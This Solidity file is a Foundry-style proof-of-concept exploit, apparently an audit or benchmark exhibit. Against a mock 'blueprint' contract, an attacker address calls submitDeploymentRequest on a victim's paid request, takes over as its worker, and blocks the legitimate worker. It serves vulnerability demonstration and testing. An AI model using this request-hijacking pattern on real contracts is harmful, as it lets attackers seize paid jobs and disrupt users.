// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L10_r1 is ExhibitHarness {
    address private constant VICTIM = address(0xB0B);
    address private constant ATTACKER = address(0xBAD);
    uint256 private constant COST = 100e18;
    uint256 private nonce;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setupPayment();

        (bytes32 projA, bytes32 reqA) = _createPaidRequest();
        (bytes32 projB, bytes32 reqB) = _createPaidRequest();

        bytes4 sel = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

        vm.prank(workerAddress);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(sel, projA, reqA)
        );
        assertTrue(okBefore, "legit pickup before failed");

        vm.prank(ATTACKER);
        (bool okAttack,) = address(blueprint).call(abi.encodeWithSelector(sel, projB, reqB));
        assertTrue(okAttack, "attacker pickup failed");

        (, address deployWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(deployWorker, ATTACKER, "attacker did not take request");

        vm.prank(workerAddress);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(sel, projB, reqB)
        );
        assertFalse(okAfter, "legit pickup after should revert");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(VICTIM, COST * 2);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPaidRequest() private returns (bytes32 pid, bytes32 req) {
        nonce++;
        pid = keccak256(abi.encodePacked("proj", nonce));
        string memory prop = "base64Proposal";
        string memory url = "serverURL";
        vm.prank(VICTIM);
        req = blueprint.createAgentWithToken(pid, prop, address(0), url, address(mockToken));
    }
}
